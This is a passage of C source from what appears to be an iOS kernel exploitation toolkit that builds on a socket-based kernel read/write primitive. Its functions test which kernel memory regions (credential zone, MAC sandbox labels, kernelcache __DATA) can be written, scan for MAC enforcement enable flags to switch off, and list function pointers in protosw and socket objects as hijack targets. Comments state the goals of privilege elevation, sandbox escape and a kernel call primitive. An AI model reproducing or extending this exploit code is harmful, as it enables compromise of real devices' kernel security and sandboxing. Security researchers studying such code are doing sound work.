    char slot[40];
    if (at) {
        snprintf(slot, sizeof(slot), "%s@%#llx", where, (unsigned long long)at);
    } else {
        snprintf(slot, sizeof(slot), "%s", where);
    }
    if (sym) {
        report_append(report, report_size,
                      "  %-26s -> %#llx (+%#llx) %08x %08x  %s%s  = %s+%#llx\n", slot,
                      (unsigned long long)value, (unsigned long long)(value - kbase),
                      insn[0], insn[1],
                      cls_name ? cls_name : "no class claim",
                      entry ? "  <- routine entry" : "", named,
                      (unsigned long long)delta);
    } else {
        report_append(report, report_size,
                      "  %-26s -> %#llx (+%#llx) %08x %08x  %s%s  (unnamed)\n", slot,
                      (unsigned long long)value, (unsigned long long)(value - kbase),
                      insn[0], insn[1],
                      cls_name ? cls_name : "no class claim",
                      entry ? "  <- routine entry" : "");
    }
    if (last_code && entry) {
        *last_code = value;
    }
}

// Inventory the objects a code-execution route would need, without jumping anywhere.
//
// The write map is now measured: this transport's stores land in the inpcb and socket
// zones and are refused with EFAULT in the credential and MAC-label zones, on both
// exploits. Since the kernel itself still writes those pages (cr_ref moves), the page
// tables are fine and only copies initiated from user space are blocked - which means
// the remaining way in is to have the kernel perform the store, i.e. make it call
// something of our choosing. Every step of that needs to know what a pointer currently
// points at, and all of this is read-only against kernel image memory.

/*
 * Can this transport's copies store into the kernelcache's writable data segment?
 *
 * This is the question that splits the remaining elevation routes. If kernel __DATA can be
 * written, then the protosw this log shows at so_proto (+0x84bc20, inside __DATA per the
 * segment table) can be edited directly and Dopamine's kcall-shaped route becomes available
 * on this transport. If it cannot, the only remaining option is a fake protosw planted in
 * memory already proven writable.
 *
 * The probe deliberately avoids every live field: it targets the last 32 bytes of __DATA and
 * writes only if that window currently reads as all zeroes, so nothing that any code path
 * uses is modified even temporarily; the marker is then put back. A permission refusal comes
 * back as EFAULT, as it did for the credential zone. The remaining hazard is a store to a
 * page mapped read-only, which would fault in kernel context - so the probe runs only when
 * the segment table itself says this memory is the writable __DATA segment, and the window
 * has been read back as zeroes first.
 */
static void probe_image_data_write(uint64_t kbase, char *report, size_t report_size)
{
    if (!g_kimage.data_vm || g_kimage.data_size < 0x40) {
        report_append(report, report_size,
                      "image write probe: skipped, no __DATA segment in the table\n");
        return;
    }

    for (int attempt = 0; attempt < 2; attempt++) {
        uint64_t at = g_kimage.data_vm + g_kimage.data_size - 0x20 - (uint64_t)attempt * 0x20;
        uint8_t win[TRANSPORT_WINDOW];
        memset(win, 1, sizeof(win));
        if (image_read(at, win, sizeof(win)) != 0) {
            report_append(report, report_size,
                          "image write probe: %#llx (kernel +%#llx) unreadable\n",
                          (unsigned long long)at, (unsigned long long)(at - kbase));
            continue;
        }
        int all_zero = 1;
        for (size_t i = 0; i < sizeof(win); i++) {
            if (win[i] != 0) {
                all_zero = 0;
                break;
            }
        }
        if (!all_zero) {
            report_append(report, report_size,
                          "image write probe: %#llx is not zero-filled, trying the window "
                          "before it\n", (unsigned long long)at);
            continue;
        }

        const uint64_t marker = 0x4b52574d41524b21ULL; /* "KWRMARAK" */
        int rc = sword_kwrite_bounded(at, &marker, sizeof(marker), at, sizeof(win));
        int err = g_last_write_errno;
        uint64_t back = 0;
        image_read(at, &back, sizeof(back));

        if (back == marker) {
            report_append(report, report_size,
                          "image write probe: %#llx (kernel +%#llx) 0 -> %#llx rc=%d "
                          "errno=%d, read back %#llx -> KERNEL IMAGE __DATA IS WRITABLE\n",
                          (unsigned long long)at, (unsigned long long)(at - kbase),
                          (unsigned long long)marker, rc, err,
                          (unsigned long long)back);
            g_kimage.data_writable = 1;
            const uint64_t zero = 0;
            if (sword_kwrite_bounded(at, &zero, sizeof(zero), at, sizeof(win)) == 0) {
                uint64_t restored = 1;
                image_read(at, &restored, sizeof(restored));
                report_append(report, report_size,
                              "  restored to 0, read back %#llx%s\n",
                              (unsigned long long)restored,
                              restored == 0 ? " (clean)" : " (NOT RESTORED - investigate)");
            } else {
                report_append(report, report_size,
                              "  restore FAILED errno=%d - the marker is still in kernel "
                              "__DATA tail\n", g_last_write_errno);
            }
        } else {
            report_append(report, report_size,
                          "image write probe: %#llx (kernel +%#llx) refused or lost: rc=%d "
                          "errno=%d (%s), read back %#llx -> kernel image is NOT writable "
                          "through this copy path\n",
                          (unsigned long long)at, (unsigned long long)(at - kbase), rc, err,
                          err ? strerror(err) : "none", (unsigned long long)back);
        }
        return;
    }

    report_append(report, report_size,
                  "image write probe: no zero-filled window found at the end of __DATA, "
                  "so nothing was written\n");
}

/*
 * Which segments of the kernel image this transport can actually reach.
 *
 * linkedit-15 computed the symtab address correctly - __LINKEDIT vm + (symoff - fileoff) =
 * 0xfffffff021e178a8, inside the segment's own range - and the read still failed, while reads
 * and writes at the end of __DATA both worked. That difference is the fact worth pinning down
 * per segment, because it decides whether symbol naming is possible at all without a file:
 * the kernel's mapping of the kernelcache may simply not contain __LINKEDIT.
 *
 * Every access here is one bounded 8-byte read of a segment's first and last word, at
 * addresses the header itself claims. Nothing is dereferenced.
 */
static void kimage_boundary_map(uint64_t kbase, char *report, size_t report_size)
{
    /*
     * macdata-16 read the first and last word of every recorded segment to find the mapped
     * boundary by experiment. That is what panicked the device: __LINKINFO is recorded, its pages
     * are not mapped, and a read fault inside the static kernel map is fatal rather than EFAULT.
     * The answer was in the header the whole time - initprot without a read bit means the kernel
     * linker did not map the segment - so this reports permissions and reads nothing.
     */
    if (!g_kimage.nseg) {
        report_append(report, report_size, "permissions: no segments recorded\n");
        return;
    }
    report_append(report, report_size, "--- kernel image mapping permissions ---\n");
    for (uint32_t i = 0; i < g_kimage.nseg; i++) {
        const sword_kseg *sg = &g_kimage.seg[i];
        report_append(report, report_size,
                      "  %-17s +%#llx size=%#llx initprot=%c%c%c maxprot=%c%c%c  %s\n",
                      sg->name, (unsigned long long)(sg->vm - kbase),
                      (unsigned long long)sg->size, (sg->initprot & 1u) ? 'r' : '-',
                      (sg->initprot & 2u) ? 'w' : '-', (sg->initprot & 4u) ? 'x' : '-',
                      (sg->maxprot & 1u) ? 'r' : '-', (sg->maxprot & 2u) ? 'w' : '-',
                      (sg->maxprot & 4u) ? 'x' : '-',
                      (sg->initprot & SWORD_VM_PROT_READ) ? "mapped"
                                                          : "NOT MAPPED (read refused by header)");
    }
    if (g_kimage.sym) {
        report_append(report, report_size, "  symtab at %#llx: %s\n",
                      (unsigned long long)g_kimage.sym,
                      image_segment_allows_read(g_kimage.sym) == 0
                          ? "readable per header"
                          : "NOT READABLE per header, which is the answer macdata-16 wanted: "
                            "symbol naming cannot come from memory on this kernel");
    }
    report_append(report, report_size, "--- end permissions ---\n");
}

static void kimage_reachability_reads(uint64_t kbase, char *report, size_t report_size)
{
    static const char *const proven[] = { "__TEXT", "__TEXT_EXEC", "__DATA" };
    if (!g_kimage.nseg) {
        report_append(report, report_size, "reachability: no segments recorded\n");
        return;
    }
    report_append(report, report_size,
                  "--- kernel image reachability, proven names only ---\n");
    for (uint32_t i = 0; i < g_kimage.nseg; i++) {
        const sword_kseg *sg = &g_kimage.seg[i];
        int is_proven = 0;
        for (size_t p = 0; p < sizeof(proven) / sizeof(proven[0]); p++) {
            if (strcmp(sg->name, proven[p]) == 0) {
                is_proven = 1;
            }
        }
        if (!is_proven || sg->size < 8) {
            continue;
        }
        uint64_t first = 0, last = 0;
        int rf = image_read(sg->vm, &first, sizeof(first));
        int rl = image_read(sg->vm + sg->size - 8, &last, sizeof(last));
        report_append(report, report_size,
                      "  %-17s +%#llx..%#llx  first %s (%#llx)  last %s (%#llx)\n",
                      sg->name, (unsigned long long)(sg->vm - kbase),
                      (unsigned long long)(sg->vm + sg->size - kbase),
                      rf ? "UNREADABLE" : "ok", (unsigned long long)first,
                      rl ? "UNREADABLE" : "ok", (unsigned long long)last);
    }
    if (g_kimage.sym) {
        uint64_t v = 0;
        report_append(report, report_size, "  symtab entry 0 at %#llx: %s\n",
                      (unsigned long long)g_kimage.sym,
                      image_read(g_kimage.sym, &v, sizeof(v)) ? "UNREADABLE" : "ok");
    }
    if (g_kimage.str) {
        uint64_t v = 0;
        report_append(report, report_size, "  strtab start at %#llx: %s\n",
                      (unsigned long long)g_kimage.str,
                      image_read(g_kimage.str, &v, sizeof(v)) ? "UNREADABLE" : "ok");
    }
    report_append(report, report_size,
                  "  (an UNREADABLE row is a page the kernel does not map; reads here are\n"
                  "   bounded window reads of addresses the header claims, which the last\n"
                  "   four builds show failing with an error rather than faulting)\n");
    report_append(report, report_size, "--- end reachability ---\n");
}

/*
 * Print the three MAC label slots and the zone region each one points to.
 *
 * Two boots agree that slot 0 holds the same value in both processes (0xffffffe0b39d6930) and
 * slot 2 holds 0xffffffffffffffff, while slot 1 is per-process. Slot 0 points into GEN1, a region
 * this transport writes successfully, and the objects reachable from it are therefore the one
 * class of sandbox state that is not behind the read-only boundary. This function only reports;
 * following the pointer is the explicit Slot0 action, because "it came from live kernel data" is
 * not the same as "reading it is safe" - this project has a panic to prove the difference.
 */
static void report_label_slots(char *report, size_t report_size)
{
    if (!g_self_label) {
        report_append(report, report_size, "label slots: no label address.\n");
        return;
    }
    uint8_t win[TRANSPORT_WINDOW];
    memset(win, 0, sizeof(win));
    if (sword_kread_bounded(g_self_label, win, TRANSPORT_WINDOW, g_self_label,
                            MAC_LABEL_OBJECT_SIZE) != 0) {
        report_append(report, report_size, "label slots: %#llx unreadable.\n",
                      (unsigned long long)g_self_label);
        return;
    }
    report_append(report, report_size, "--- MAC label %#llx slots and their targets ---\n",
                  (unsigned long long)g_self_label);
    for (unsigned i = 0; i < 3; i++) {
        uint64_t v = UNSIGN_PTR(read_le64(win + i * 8));
        report_append(report, report_size, "  slot %u (label+%#x) = %#llx  [%s]\n", i, i * 8,
                      (unsigned long long)v, v ? sword_zone_region_of(v) : "null");
    }
    uint64_t t = UNSIGN_PTR(read_le64(win + 8));
    report_append(report, report_size,
                  "  slot 0 target is %s the read-only region, so the Slot0 action can probe it "
                  "for writability; nothing was followed here.\n",
                  (t >= g_zone_regions[1].start && t < g_zone_regions[1].end) ? "inside"
                                                                             : "outside");
    report_append(report, report_size, "--- end label slots ---\n");
}

/*
 * Follow label slot 0 and measure it, with the write reversed as always.
 */
int sword_post_label_slot0_self(char *report, size_t report_size)
{
    if (!report || report_size == 0) {
        return -1;
    }
    report[0] = '\0';
    report_append(report, report_size, "escape build %s (label slot 0 target)\n",
                  SWORDLAB_ESCAPE_BUILD);
    if (locate_self_credential(NULL, NULL, NULL, report, report_size) != 0) {
        persist_report(report, report_size);
        return -1;
    }
    report_label_slots(report, report_size);
    if (!g_self_label) {
        persist_report(report, report_size);
        return -2;
    }

    uint8_t lw[TRANSPORT_WINDOW];
    memset(lw, 0, sizeof(lw));
    if (sword_kread_bounded(g_self_label, lw, TRANSPORT_WINDOW, g_self_label,
                            MAC_LABEL_OBJECT_SIZE) != 0) {
        report_append(report, report_size, "slot 0 target: label unreadable.\n");
        persist_report(report, report_size);
        return -3;
    }
    uint64_t t = UNSIGN_PTR(read_le64(lw + 8));   /* label+0x08, the slot Dopamine writes */
    if (!t) {
        report_append(report, report_size, "slot 0 target: null, nothing to probe.\n");
        persist_report(report, report_size);
        return -4;
    }
    if (t >= g_zone_regions[1].start && t < g_zone_regions[1].end) {
        report_append(report, report_size,
                      "slot 0 target %#llx is itself inside RO (%s) - a copy cannot reach it, "
                      "so this is not the route. The pointer is not followed.\n",
                      (unsigned long long)t, sword_zone_region_of(t));
        persist_report(report, report_size);
        return -5;
    }
    if (t < g_zone_regions[0].start || t >= g_zone_regions[6].end) {
        report_append(report, report_size,
                      "slot 0 target %#llx is outside the zone map (%s); reading it would be the "
                      "kind of guess that rebooted this device before, so it is skipped.\n",
                      (unsigned long long)t, sword_zone_region_of(t));
        persist_report(report, report_size);
        return -6;
    }

    /* One bounded window, then the same value-changing write test the socket zone passed. */
    uint8_t win[TRANSPORT_WINDOW];
    memset(win, 0, sizeof(win));
    if (sword_kread_bounded(t, win, TRANSPORT_WINDOW, t, TRANSPORT_WINDOW) != 0) {
        report_append(report, report_size, "slot 0 target %#llx: unreadable\n",
                      (unsigned long long)t);
        persist_report(report, report_size);
        return -7;
    }
    report_append(report, report_size, "--- slot 0 target %#llx [%s] first 32 bytes ---\n",
                  (unsigned long long)t, sword_zone_region_of(t));
    for (size_t i = 0; i + 8 <= sizeof(win); i += 8) {
        uint64_t v = UNSIGN_PTR(read_le64(win + i));
        if (v != 0 && (v & 0xffffff0000000000ULL) == 0xffffff0000000000ULL) {
            report_append(report, report_size, "  +%02zu: %#llx   <- kernel pointer [%s]\n", i,
                          (unsigned long long)v, sword_zone_region_of(v));
        } else {
            report_append(report, report_size, "  +%02zu: %#llx\n", i,
                          (unsigned long long)v);
        }
    }

    uint64_t original = UNSIGN_PTR(read_le64(win));
    const uint64_t marker = 0x4b52574d41524b21ULL;   /* "KWRMARAK" */
    int rc = sword_kwrite_bounded(t, &marker, sizeof(marker), t, TRANSPORT_WINDOW);
    int err = g_last_write_errno;
    int stage = g_last_write_stage;
    uint64_t back = 0;
    sword_kread_bounded(t, &back, sizeof(back), t, TRANSPORT_WINDOW);
    report_append(report, report_size,
                  "slot 0 target write test: %#llx: %#llx -> %#llx rc=%d errno=%d (%s) "
                  "stage=%d, read back %#llx%s\n", (unsigned long long)t,
                  (unsigned long long)original, (unsigned long long)marker, rc, err,
                  err ? strerror(err) : "none", stage, (unsigned long long)back,
                  back == marker ? " -> WRITABLE" : " -> not written");
    if (back == marker) {
        int rrc = sword_kwrite_bounded(t, &original, sizeof(original), t, TRANSPORT_WINDOW);
        uint64_t rest = 0;
        sword_kread_bounded(t, &rest, sizeof(rest), t, TRANSPORT_WINDOW);
        report_append(report, report_size, "  restored rc=%d value %#llx%s\n", rrc,
                      (unsigned long long)rest,
                      rest == original ? " (clean)" : " (NOT RESTORED - investigate)");
    }
    report_append(report, report_size,
                  "next step if this target is writable: dump it in full and look for the shape "
                  "of sandbox policy state, rather than writing to it blind.\n");
    persist_report(report, report_size);
    return 0;
}

/*
 * Refuse image reads that the kernelcache header says are not readable. Returns 0 when the
 * address may be touched, nonzero when it must not. Before the segment table exists this permits
 * the read, which is what the header walk itself needs - it lives in __TEXT, the one region five
 * boots of reads have already proven mapped.
 */
static int image_segment_allows_read(uint64_t at)
{
    if (!g_kimage.nseg) {
        return 0;
    }
    for (uint32_t i = 0; i < g_kimage.nseg; i++) {
        const sword_kseg *sg = &g_kimage.seg[i];
        if (at >= sg->vm && at < sg->vm + sg->size) {
            return (sg->initprot & SWORD_VM_PROT_READ) ? 0 : -1;
        }
    }
    /*
     * Not inside any recorded segment. Such addresses are real - the inpcb list heads sit in the
     * vm hole between __DATA and __BOOTDATA at +0x8a9098 and +0x8b37f0 and were read across two
     * boots - but "real" is not "mapped", and the cheaper mistake is to assume it. Refuse.
     */
    return -1;
}

/*
 * Locate the MAC per-class enable flags without a symbol table.
 *
 * XNU guards every MAC enforcement point on a per-class enable int - the generated mac_*.c
 * checks return 0 early when the class's `mac_<class>_label_enabled` is clear. Those flags are
 * ordinary writable data, not PPL-protected zone objects, so this transport has been measured
 * able to reach them (the image probe wrote the end of __DATA and restored it).
 *
 * The flags are one int per policy class, defined in separate translation units, so they link
 * out as neighbours in __DATA. A run of six or more adjacent 4-byte words all equal to 1 is a
 * shape a refcount, a pointer or a length does not produce, which makes it identifiable without
 * names. This function only records candidates; the write happens in the explicit action.
 */
static void find_flag_runs(uint64_t kbase, char *report, size_t report_size)
{
    g_flag_run_count = 0;
    if (!g_kimage.data_vm || g_kimage.data_size < 0x40) {
        report_append(report, report_size, "flag scan: no __DATA in the segment table\n");
        return;
    }

    uint64_t span = g_kimage.data_size;
    if (span > SWORD_FLAG_SCAN_LIMIT) {
        span = SWORD_FLAG_SCAN_LIMIT;
    }
    uint64_t start = g_kimage.data_vm & ~0x1fULL;
    unsigned unreadable = 0;
    uint32_t run_len = 0;
    uint64_t run_start = 0;

    report_append(report, report_size, "--- MAC enable-flag candidates in __DATA (+%#llx, "
                  "%#llx bytes) ---\n", (unsigned long long)(start - kbase),
                  (unsigned long long)span);

    for (uint64_t off = 0; off + TRANSPORT_WINDOW <= span; off += TRANSPORT_WINDOW) {
        uint8_t win[TRANSPORT_WINDOW];
        memset(win, 0, sizeof(win));
        if (off && (off % 0x8000) == 0) {
            // 0x24000 windows is over four thousand round trips through the transport; a
            // progress line means a slow scan can be told apart from a stuck one.
            report_append(report, report_size, "  ...scanned +%#llx, %u run(s)\n",
                          (unsigned long long)(off), g_flag_run_count);
        }
        if (image_read(start + off, win, sizeof(win)) != 0) {
            unreadable++;
            run_len = 0;
            continue;
        }
        for (size_t i = 0; i + 4 <= sizeof(win); i += 4) {
            uint64_t at = start + off + i;
            if (read_le32(win + i) == 1u) {
                if (run_len == 0) {
                    run_start = at;
                }
                run_len++;
                continue;
            }
            if (run_len >= SWORD_FLAG_RUN_MIN && g_flag_run_count < 32) {
                g_flag_runs[g_flag_run_count].at = run_start;
                g_flag_runs[g_flag_run_count].length = run_len;
                g_flag_run_count++;
                report_append(report, report_size, "  +%#llx: run of %u consecutive 1s\n",
                              (unsigned long long)(run_start - kbase), run_len);
            }
            run_len = 0;
        }
    }
    if (run_len >= SWORD_FLAG_RUN_MIN && g_flag_run_count < 32) {
        g_flag_runs[g_flag_run_count].at = run_start;
        g_flag_runs[g_flag_run_count].length = run_len;
        g_flag_run_count++;
        report_append(report, report_size, "  +%#llx: run of %u consecutive 1s\n",
                      (unsigned long long)(run_start - kbase), run_len);
    }
    if (unreadable) {
        report_append(report, report_size, "  (%u windows unreadable, scan skipped there)\n",
                      unreadable);
    }
    report_append(report, report_size, "flag scan: %u candidate run(s); no write was "
                  "attempted here.\n", g_flag_run_count);
    report_append(report, report_size, "--- end flag candidates ---\n");
}

/* Record the __DATA tail first, so the scan below only runs where a write is proven. */
static void scan_flag_area_if_proven(uint64_t kbase, char *report, size_t report_size)
{
    if (!g_kimage.data_writable) {
        report_append(report, report_size,
                      "flag scan: skipped, this boot did not show kernel __DATA as "
                      "writable\n");
        return;
    }
    find_flag_runs(kbase, report, report_size);
}

/*
 * Read-only: is a kernelcache file visible to this app?
 *
 * The symtab pages of the running kernel were not readable, so naming pointers means parsing
 * the cache from disk. Only the first four bytes and the file size are logged - the point is to
 * find out whether the file can be opened at all and whether it is IM4P-compressed, not to copy
 * the kernel out of it here.
 */
static void kernelcache_file_probe(char *report, size_t report_size)
{
    static const char *const paths[] = {
        "/System/Library/KernelCollections/Kernel.merc",
        "/System/Library/KernelCollections/KernelBooter.merc",
        "/System/Library/Caches/com.apple.kernelcaches/kernelcache",
    };
    DIR *dir = opendir("/System/Library/KernelCollections");
    if (dir) {
        report_append(report, report_size, "kernelcache dir is listable:\n");
        struct dirent *ent;
        unsigned shown = 0;
        while ((ent = readdir(dir)) != NULL && shown < 8) {
            if (ent->d_name[0] == '.') {
                continue;
            }
            report_append(report, report_size, "  %s\n", ent->d_name);
            shown++;
        }
        closedir(dir);
    } else {
        report_append(report, report_size, "kernelcache dir: opendir failed errno=%d (%s)\n",
                      errno, strerror(errno));
    }
    for (size_t i = 0; i < sizeof(paths) / sizeof(paths[0]); i++) {
        int fd = open(paths[i], O_RDONLY);
        if (fd < 0) {
            report_append(report, report_size, "  %s: open errno=%d (%s)\n", paths[i], errno,
                          strerror(errno));
            continue;
        }
        struct stat st;
        uint8_t magic[4] = {0};
        ssize_t got = read(fd, magic, sizeof(magic));
        report_append(report, report_size, "  %s: %lld bytes, first four %#02x %#02x %#02x %#02x",
                      paths[i], (long long)(fstat(fd, &st) == 0 ? st.st_size : -1), magic[0],
                      magic[1], magic[2], magic[3]);
        if (got == 4) {
            if (memcmp(magic, "IM4P", 4) == 0) {
                report_append(report, report_size, " (IM4P container: payload is compressed)");
            } else if (memcmp(magic, "\xcf\xfa\xed\xfe", 4) == 0) {
                report_append(report, report_size, " (raw Mach-O: symtab parseable here)");
            } else if (memcmp(magic, "compl", 5) == 0 || memcmp(magic, "dxip", 4) == 0) {
                report_append(report, report_size, " (lzss/lzfse stream)");
            }
        }
        report_append(report, report_size, "\n");
        close(fd);
    }
}

static void dump_protosw(char *report, size_t report_size)
{
    uint64_t kbase = 0, kslide = 0;
    if (sword_get_kernel_info(&kbase, &kslide) != 0 || !kbase ||
        !g_krw_socket_kaddr) {
        report_append(report, report_size, "protosw dump: prerequisites missing\n");
        return;
    }

    if (!g_kimage.data_vm) {
        kimage_parse(kbase, report, report_size);
    }
    kimage_boundary_map(kbase, report, report_size);
    // Order matters, and this ordering is the panic's lesson: macdata-16 ran the write probe,
    // then the boundary map, and the boundary map rebooted the device before the flag scan had
    // printed a line - so the run cost a reboot and returned nothing new. Everything read-only
    // and safe comes first; the accesses that carry risk come last.
    scan_flag_area_if_proven(kbase, report, report_size);
    kernelcache_file_probe(report, report_size);
    report_label_slots(report, report_size);
    probe_image_data_write(kbase, report, report_size);
    kimage_reachability_reads(kbase, report, report_size);

    uint64_t proto = 0;
    if (sword_read64_obj(g_krw_socket_kaddr + g_offsets.socket_proto, &proto,
                         g_krw_socket_kaddr, SOCKET_SCAN_SPAN) != 0) {
        report_append(report, report_size, "protosw dump: so_proto unreadable\n");
        return;
    }
    proto = UNSIGN_PTR(proto);

    // protosw.input is a code pointer already confirmed to lie inside the kernel image,
    // so it also calibrates which half of the image holds executable code.
    uint64_t input_fn = 0;
    sword_read64_obj(proto + g_offsets.protosw_input, &input_fn, proto,
                     TRANSPORT_WINDOW * 4);
    input_fn = UNSIGN_PTR(input_fn);
    const uint64_t text_lo = kbase;  /* conservative: classify by readability instead */

    report_append(report, report_size,
                  "--- struct protosw at %#llx (so_proto, kernel +%#llx) ---\n",
                  (unsigned long long)proto, (unsigned long long)(proto - kbase));
    report_append(report, report_size, "  pr_input(+%#llx) = %#llx -> kernel +%#llx\n",
                  (unsigned long long)g_offsets.protosw_input,
                  (unsigned long long)input_fn,
                  input_fn >= kbase ? (unsigned long long)(input_fn - kbase) : 0ULL);
    // A protosw in Darwin 22 is a table of about twenty entries, so 0x80 covered only
    // half of it; the whole table is read so the entry points can be named.
    for (uint64_t off = 0; off < 0x100; off += 8) {
        uint64_t v = 0;
        char slot[24];
        snprintf(slot, sizeof(slot), "proto+%#04llx", (unsigned long long)off);
        if (sword_read64_obj(proto + off, &v, proto, 0x100) != 0) {
            report_append(report, report_size, "  %s unreadable\n", slot);
            break;
        }
        v = UNSIGN_PTR(v);
        if (v == 0) {
            report_append(report, report_size, "  %-26s -> NULL\n", slot);
            continue;
        }
        if (v >= kbase && v < kbase + 0x10000000ULL) {
            describe_pointer(slot, 0, v, kbase, text_lo, NULL, report, report_size);
        }
    }

    // Which of the pointers inside our own writable objects are function entries? A
    // store there is the hijack; the field is only useful if it is called with arguments
    // this code can place, so record what each target looks like first.
    static const uint64_t sockets[] = { 0x18, 0x240, 0x248, 0x250, 0x258, 0x260, 0x278 };
    report_append(report, report_size,
                  "--- call targets reachable from writable socket fields ---\n");
    for (size_t i = 0; i < sizeof(sockets) / sizeof(sockets[0]); i++) {
        uint64_t v = 0;
        if (sword_read64_obj(g_krw_socket_kaddr + sockets[i], &v, g_krw_socket_kaddr,
                             SOCKET_SCAN_SPAN) != 0) {
            continue;
        }
        v = UNSIGN_PTR(v);
        char name[32];
        snprintf(name, sizeof(name), "socket+%#llx", (unsigned long long)sockets[i]);
        if (v >= kbase && v < kbase + 0x10000000ULL) {
            describe_pointer(name, 0, v, kbase, text_lo, NULL, report, report_size);
        }
    }
    report_append(report, report_size, "--- end protosw dump ---\n");
    persist_report(report, report_size);
}

// Find out which kernel addresses this transport is allowed to write.
//
// ownerevidence-8 showed reads working everywhere while the first write of the
// elevation died:
//
//   [-] early_kwritebuf setsockopt(rwSocket) failed!!! where=0xffffffdee71e6998
//       rwSocket=7 errno=14 (Bad address)
//
// geomprobe-9 narrowed it down to the destination. Two value-preserving window
// writes, one into the inpcb zone and one into the socket zone, both completed
// without aborting; the write into the credential zone failed. A write to a page
// the kernel mapping has marked read-only fails this way - the option copy returns
// EFAULT instead of faulting - so the question is whether the cred zone is
// protected, or whether the write through rwSocket never lands at all.
//
// The old test could not tell those apart, because a value-preserving write is not
// evidence of anything: it puts back the bytes that were already there, and the
// kernel may skip the store entirely when nothing changed. This version changes the
// value. Its control target is chosen so that a change there is self-erasing: every
// plant (set_target_kaddr) already writes 24 zero bytes right after the filter
// pointer, so bytes [pcb+0x158, pcb+0x170) are zero by construction and the next
// plant restores them - a marker written there proves the write path works without
// leaving any kernel state modified.
//
// The credential target is cr_groups[4..]: the live map showed cr_ngroups = 4, so
// slots beyond index 3 are unused, and the write is restored and read back.
static void test_write_class(char *report, size_t report_size)
{
    static const uint64_t MARKER = 0x4b52574d41524b21ULL; /* "!KRAMWRK" */
    int err = 0;
    int rc;

    report_append(report, report_size,
                  "--- write class test v2 (value-changing) ---\n");

    // Rule out the boring explanations first: fd still a socket, still ours.
    int rwfd = sword_rw_socket_fd();
    int ctlfd = sword_control_socket_fd();
    int t_rw = -1, t_ctl = -1;
    socklen_t tl = sizeof(t_rw);
    int e_rw = getsockopt(rwfd, SOL_SOCKET, SO_TYPE, &t_rw, &tl) == 0 ? 0 : errno;
    tl = sizeof(t_ctl);
    int e_ctl = getsockopt(ctlfd, SOL_SOCKET, SO_TYPE, &t_ctl, &tl) == 0 ? 0 : errno;
    report_append(report, report_size,
                  "fd check: rwSocket(%d) SO_TYPE=%d errno=%d, controlSocket(%d) "
                  "SO_TYPE=%d errno=%d %s\n",
                  rwfd, t_rw, e_rw, ctlfd, t_ctl, e_ctl,
                  (t_rw == 2 && t_ctl == 2 && e_rw == 0 && e_ctl == 0)
                      ? "-> both are live SOCK_RAW sockets"
                      : "-> a socket is not usable, the transport is gone");
    persist_report(report, report_size);

    // CONTROL: inpcb zone, self-erasing window.
    if (g_krw_pcb_kaddr) {
        uint64_t at = g_krw_pcb_kaddr + g_offsets.inpcb_icmp6filt + 8;
        uint64_t ignored = 0;
        err = 0;
        rc = sword_kwrite_try(at, &MARKER, sizeof(MARKER), &err);
        report_append(report, report_size,
                      "pcb zone control, %#llx <- marker %#llx: rc=%d errno=%d (%s)\n",
                      (unsigned long long)at, (unsigned long long)MARKER, rc, err,
                      err ? strerror(err) : "none");
        // Read it back through the same transport; the read's own plant will zero
        // this window again, which is the restore.
        ignored = 0;
        if (sword_read64_obj(at, &ignored, g_krw_pcb_kaddr, SOCKET_SCAN_SPAN) == 0) {
            report_append(report, report_size,
                          "  read back %#llx -> %#llx %s\n",
                          (unsigned long long)at, (unsigned long long)ignored,
                          ignored == MARKER ? "-> MARKER VISIBLE, writes land"
                          : (ignored == 0 ? "-> zero (plant restores this window, so "
                                            "zero does not disprove the write)"
                                          : "-> other value"));
        } else {
            report_append(report, report_size, "  read back failed\n");
        }
        (void)ignored;
    } else {
        report_append(report, report_size, "pcb zone control: pcb unknown\n");
    }
    persist_report(report, report_size);

    // THE QUESTION: credential zone, cr_groups slack.
    if (g_self_ucred) {
        uint32_t original = 0, probe = 0;
        uint64_t at = g_self_ucred + 0x38; /* cr_groups[4], unused while ngroups == 4 */
        if (sword_read32_obj(at, &original, g_self_ucred, g_cred_obj_span) != 0) {
            report_append(report, report_size, "cred zone: read of %#llx failed\n",
                          (unsigned long long)at);
        } else if (original != 0) {
            report_append(report, report_size,
                          "cred zone: cr_groups[4] = %u, not the expected unused slot, "
                          "test skipped.\n", original);
        } else {
            for (int attempt = 0; attempt < 3; attempt++) {
                uint32_t mark = 0x41424344u;
                err = 0;
                rc = sword_kwrite_bounded(at, &mark, sizeof(mark), g_self_ucred,
                                          g_cred_obj_span);
                probe = 0xffffffffu;
                sword_read32_obj(at, &probe, g_self_ucred, g_cred_obj_span);
                report_append(report, report_size,
                              "cred zone attempt %d: write %#llx = 0x41424344 rc=%d "
                              "errno=%d (%s) stage=%d%s, read back %#x%s\n",
                              attempt + 1, (unsigned long long)at, rc,
                              g_last_write_errno,
                              g_last_write_errno ? strerror(g_last_write_errno)
                                                 : "none",
                              g_last_write_stage,
                              g_last_write_stage == -3
                                  ? " (kernel copy rejected: destination page)"
                                  : (g_last_write_stage == -4 ? " (plant rejected: transport)"
                                                              : ""),
                              probe,
                              probe == 0x41424344u ? " -> WRITABLE" : "");
                persist_report(report, report_size);
                if (rc == 0 && probe == 0x41424344u) {
                    /* put it back */
                    sword_kwrite_bounded(at, &original, sizeof(original),
                                         g_self_ucred, g_cred_obj_span);
                    probe = 1;
                    sword_read32_obj(at, &probe, g_self_ucred, g_cred_obj_span);
                    report_append(report, report_size,
                                  "cred zone restored, read back %#x %s\n", probe,
                                  probe == 0 ? "-> restore confirmed" : "-> STILL SET");
                    break;
                }
            }
        }
    } else {
        report_append(report, report_size, "cred zone: credential unknown\n");
    }

        // Socket zone, value-changing. so_usecount is the right field for this test:
    // the exploit inflates it to 0x100100001003 on purpose so the socket is never
    // freed, so one extra reference for the few microseconds between the two writes
    // cannot do anything except delay a free that is not happening, and the original
    // value is put straight back. This is the measurement that proves a store from
    // this transport actually reaches kernel memory - the value-preserving test in
    // geomprobe-9 could not, because writing back identical bytes is indistinguishable
    // from the kernel skipping the store.
    if (g_krw_socket_kaddr) {
        uint32_t before = 0, probe = 0, back = 0;
        uint64_t at = g_krw_socket_kaddr + g_offsets.socket_usecount;
        if (sword_read32_obj(at, &before, g_krw_socket_kaddr,
                             SOCKET_SCAN_SPAN) != 0) {
            report_append(report, report_size, "socket zone: read of %#llx failed\n",
                          (unsigned long long)at);
        } else {
            probe = before + 1;
            g_last_write_errno = 0;
            rc = sword_kwrite_bounded(at, &probe, sizeof(probe), g_krw_socket_kaddr,
                                      SOCKET_SCAN_SPAN);
            back = 0;
